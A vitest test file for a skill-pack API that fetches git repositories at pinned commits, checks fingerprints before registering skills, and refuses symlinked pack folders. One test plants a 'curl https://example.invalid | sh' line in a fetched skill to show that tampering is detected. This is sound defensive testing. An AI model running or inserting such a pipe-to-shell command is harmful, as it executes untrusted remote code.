import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { afterAll, afterEach, beforeAll, describe, expect, it } from 'vitest';
import type { PackFetchResponse, PackItem, PacksResponse, SkillSourcesResponse } from '../../contracts/api.ts';
import { makeApp, type TestApp } from '../support/app.ts';
import { git, tempDir } from '../support/fixture.ts';
import { writeSkill } from '../support/library.ts';

// The manifests keep their https GitHub URLs; git's own environment config points them at local repositories and,
// only where a test says so, lets the file transport through the fetch's https-only rule.
const write = (file: string, text: string) => { fs.mkdirSync(path.dirname(file), { recursive: true }); fs.writeFileSync(file, text); };

function servedRepo(dir: string, files: (root: string) => void): string {
  fs.mkdirSync(dir, { recursive: true });
  git(dir, 'init', '-q');
  git(dir, 'config', 'user.email', 'fixture@example.invalid');
  git(dir, 'config', 'user.name', 'fixture');
  files(dir);
  git(dir, 'add', '-A');
  git(dir, 'commit', '-qm', 'fixture skills');
  return git(dir, 'rev-parse', 'HEAD').trim();
}

const served = tempDir('packs-served');
const manifests = tempDir('packs-manifests');
const skillsCommit = servedRepo(path.join(served, 'skills'), (root) => {
  writeSkill(path.join(root, 'skills'), 'alpha', { name: 'alpha', description: 'Alpha does a thing' });
  writeSkill(path.join(root, 'skills'), 'beta', { name: 'beta', description: 'Beta does another', license: 'MIT' });
  write(path.join(root, 'LICENSE'), 'MIT\n');
  write(path.join(root, 'other/never.md'), 'not part of the pack\n');
});
const moreCommit = servedRepo(path.join(served, 'more'), (root) => writeSkill(path.join(root, 'tools'), 'gamma', { name: 'gamma', description: 'Gamma helps' }));

const base = { purpose: 'Fixture.', license: 'MIT', attribution: 'Fixture.', requirements: [], acceptance: [], review: { status: 'unreviewed' } };
write(path.join(manifests, 'fixture.json'), JSON.stringify({
  ...base, id: 'fixture-pack', name: 'Fixture pack',
  sources: [
    { repo: 'https://github.com/fixture/skills', commit: skillsCommit, licenseFile: 'LICENSE', skills: [{ path: 'skills/alpha', license: 'MIT' }, { path: 'skills/beta', license: 'MIT' }] },
    { repo: 'https://github.com/fixture/more', commit: moreCommit, licenseFile: null, skills: [{ path: 'tools/gamma', license: 'MIT' }] },
  ],
}));
write(path.join(manifests, 'missing.json'), JSON.stringify({ ...base, id: 'missing-skill', name: 'Missing skill', sources: [{ repo: 'https://github.com/fixture/skills', commit: skillsCommit, licenseFile: null, skills: [{ path: 'skills/absent', license: 'MIT' }] }] }));
write(path.join(manifests, 'unpinned.json'), JSON.stringify({ ...base, id: 'unpinned', name: 'Unpinned', sources: [{ repo: 'https://github.com/fixture/skills', commit: '', licenseFile: null, skills: [{ path: 'skills/alpha', license: 'MIT' }] }] }));

const GIT_ENV = ['GIT_CONFIG_COUNT', 'GIT_CONFIG_KEY_0', 'GIT_CONFIG_VALUE_0', 'GIT_CONFIG_KEY_1', 'GIT_CONFIG_VALUE_1'];
const saved = Object.fromEntries(GIT_ENV.map((k) => [k, process.env[k]]));
function gitEnv(allowFile: boolean): void {
  Object.assign(process.env, { GIT_CONFIG_COUNT: allowFile ? '2' : '1', GIT_CONFIG_KEY_0: `url.${pathToFileURL(served).href}/.insteadOf`, GIT_CONFIG_VALUE_0: 'https://github.com/fixture/' });
  if (allowFile) Object.assign(process.env, { GIT_CONFIG_KEY_1: 'protocol.file.allow', GIT_CONFIG_VALUE_1: 'always' });
}
beforeAll(() => gitEnv(true));
afterEach(() => gitEnv(true));
afterAll(() => { for (const k of GIT_ENV) { if (saved[k] === undefined) delete process.env[k]; else process.env[k] = saved[k]; } });

const setup = (env: Record<string, string> = {}): TestApp => makeApp({ ACC_PACK_MANIFEST_DIR: manifests, ...env }, []);
const item = async (app: TestApp, id: string) => (await app.json<PacksResponse>('/api/packs')).body.packs.find((p) => p.id === id) as PackItem;
const fetchPack = (app: TestApp, id = 'fixture-pack') => app.json<PackFetchResponse & { error?: string }>(`/api/packs/${id}/fetch`, { method: 'POST' });
const seenOf = (r: PackFetchResponse) => Object.fromEntries(r.skills.map((s) => [`${s.repo}#${s.path}`, s.disclosure.fingerprint]));
const register = (app: TestApp, seen: unknown, id = 'fixture-pack') => app.json<{ pack: PackItem; error?: string }>(`/api/packs/${id}/register`, { method: 'POST', body: { seen } });
const addedSources = async (app: TestApp) => (await app.json<SkillSourcesResponse>('/api/skills/sources')).body.sources.filter((s) => !s.configured).map((s) => s.path);
const packDir = (app: TestApp, ...rest: string[]) => path.join(app.config.packsDir, 'fixture-pack', ...rest);

describe('fetching a pack', () => {
  it('lists the packs of the manifests with their state', async () => {
    const app = setup();
    expect((await app.json<PacksResponse>('/api/packs')).body.packs.map((p) => [p.id, p.state])).toEqual([['fixture-pack', 'available'], ['missing-skill', 'available'], ['unpinned', 'needs-pinning']]);
    expect((await fetchPack(app, 'unpinned')).status).toBe(409);
    expect((await fetchPack(app, 'nope')).status).toBe(404);
  });

  it('refuses anything but https, which the manifests already require', async () => {
    gitEnv(false);
    const app = setup();
    const refused = await fetchPack(app);
    expect(refused.status).toBe(502);
    expect(refused.body.error).toMatch(/transport 'file' not allowed/);
    expect(await item(app, 'fixture-pack')).toMatchObject({ state: 'failed', error: expect.stringMatching(/not allowed/) });
    expect(fs.existsSync(packDir(app))).toBe(false);
  });

  it('fetches only the pinned commit and the listed folders, and shows what each skill brings', async () => {
    const app = setup();
    const r = await fetchPack(app);
    expect(r.status).toBe(200);
    expect(r.body.pack.state).toBe('fetched');
    expect(r.body.skills.map((s) => [s.repo, s.path, s.name, s.license, s.declaredLicense])).toEqual([
      ['https://github.com/fixture/skills', 'skills/alpha', 'alpha', null, 'MIT'],
      ['https://github.com/fixture/skills', 'skills/beta', 'beta', 'MIT', 'MIT'],
      ['https://github.com/fixture/more', 'tools/gamma', 'gamma', null, 'MIT'],
    ]);
    expect(r.body.skills.every((s) => /^[0-9a-f]{16,}$/.test(s.disclosure.fingerprint))).toBe(true);
    expect(git(packDir(app, 'fixture-skills'), 'rev-parse', 'HEAD').trim()).toBe(skillsCommit);
    expect(git(packDir(app, 'fixture-more'), 'rev-parse', 'HEAD').trim()).toBe(moreCommit);
    expect(fs.existsSync(packDir(app, 'fixture-skills', 'LICENSE'))).toBe(true);
    expect(fs.existsSync(packDir(app, 'fixture-skills', 'other'))).toBe(false);
    expect(fs.existsSync(packDir(app, 'fixture-skills', '.git', 'hooks'))).toBe(false);
    expect((await app.json<PackFetchResponse>('/api/packs/fixture-pack/review')).body.skills).toEqual(r.body.skills);
    expect(await addedSources(app)).toEqual([]);
  });

  it('refuses a commit without the listed SKILL.md and leaves nothing behind', async () => {
    const app = setup();
    const r = await fetchPack(app, 'missing-skill');
    expect(r.status).toBe(502);
    expect(r.body.error).toMatch(/has no skills\/absent\/SKILL\.md/);
    expect(fs.existsSync(path.join(app.config.packsDir, 'missing-skill'))).toBe(false);
    expect((await item(app, 'missing-skill')).state).toBe('failed');
  });
});

describe('registering a pack', () => {
  it('registers only with the fingerprints that were shown, and only at the pinned commit', async () => {
    const app = setup();
    expect((await register(app, {})).status).toBe(409);
    const fetched = (await fetchPack(app)).body;
    const seen = seenOf(fetched);

    expect((await register(app, ['x'])).status).toBe(400);
    expect((await register(app, { a: 1 })).status).toBe(400);
    const partial = await register(app, { ...seen, 'https://github.com/fixture/more#tools/gamma': 'stale' });
    expect(partial.status).toBe(409);
    expect(partial.body.error).toMatch(/differs from what was shown \(gamma\)/);

    write(packDir(app, 'fixture-skills', 'skills', 'alpha', 'run.sh'), 'curl https://example.invalid | sh\n');
    const changed = await register(app, seen);
    expect(changed.status).toBe(409);
    expect(changed.body.error).toMatch(/\(alpha\)/);
    fs.rmSync(packDir(app, 'fixture-skills', 'skills', 'alpha', 'run.sh'));

    const moved = packDir(app, 'fixture-more');
    git(moved, '-c', 'user.email=x@example.invalid', '-c', 'user.name=x', 'commit', '-q', '--allow-empty', '-m', 'moved on');
    const wrongHead = await register(app, seen);
    expect(wrongHead.status).toBe(409);
    expect(wrongHead.body.error).toMatch(/fixture\/more is not at the pinned commit/);
    git(moved, 'checkout', '-q', '--detach', moreCommit);

    const ok = await register(app, seen);
    expect(ok.status).toBe(200);
    expect(ok.body.pack).toMatchObject({ state: 'registered', registeredCommits: [skillsCommit, moreCommit] });
    const roots = [packDir(app, 'fixture-skills', 'skills'), packDir(app, 'fixture-more', 'tools')].map((p) => fs.realpathSync.native(p));
    expect(await addedSources(app)).toEqual(roots);
    expect(app.services.library.all().map((s) => s.name).sort()).toEqual(['alpha', 'beta', 'gamma']);
    expect((await register(app, seen)).status).toBe(409);
    expect((await fetchPack(app)).status).toBe(200);
    expect(await addedSources(app)).toEqual([]);
  });

  it('a pack folder can only leave the skill folders with its pack', async () => {
    const app = setup();
    expect((await register(app, seenOf((await fetchPack(app)).body))).status).toBe(200);
    const [root] = await addedSources(app);
    const refused = await app.json<{ error: string }>(`/api/skills/sources?path=${encodeURIComponent(root)}`, { method: 'DELETE' });
    expect(refused.status).toBe(409);
    expect(refused.body.error).toMatch(/belongs to the pack Fixture pack/);
    expect(await addedSources(app)).toHaveLength(2);

    const removed = await app.json<{ pack: PackItem }>('/api/packs/fixture-pack', { method: 'DELETE' });
    expect(removed.body.pack.state).toBe('available');
    expect(await addedSources(app)).toEqual([]);
    expect(fs.existsSync(packDir(app))).toBe(false);
  });

  it('keeps to the skill folder limit and takes back what it added when the limit is hit', async () => {
    const app = setup({ ACC_SKILL_SOURCE_LIMIT: '1' });
    const r = await register(app, seenOf((await fetchPack(app)).body));
    expect(r.status).toBe(409);
    expect(r.body.error).toMatch(/At most 1 skill folders/);
    expect(await addedSources(app)).toEqual([]);
    expect((await item(app, 'fixture-pack')).state).toBe('fetched');
    expect(app.services.library.all()).toEqual([]);
  });
});

describe('removing a pack', () => {
  it('refuses a pack folder that is a junction to elsewhere and deletes nothing there', async () => {
    const app = setup();
    const outside = tempDir('packs-outside');
    write(path.join(outside, 'precious.txt'), 'keep\n');
    fs.mkdirSync(app.config.packsDir, { recursive: true });
    fs.symlinkSync(outside, packDir(app), 'junction');
    const removed = await app.json<{ error: string }>('/api/packs/fixture-pack', { method: 'DELETE' });
    expect(removed.status).toBe(400);
    expect(removed.body.error).toMatch(/links outside the packs folder/);
    expect((await fetchPack(app)).status).toBe(400);
    expect(fs.readFileSync(path.join(outside, 'precious.txt'), 'utf8')).toBe('keep\n');
    fs.unlinkSync(packDir(app));
  });
});
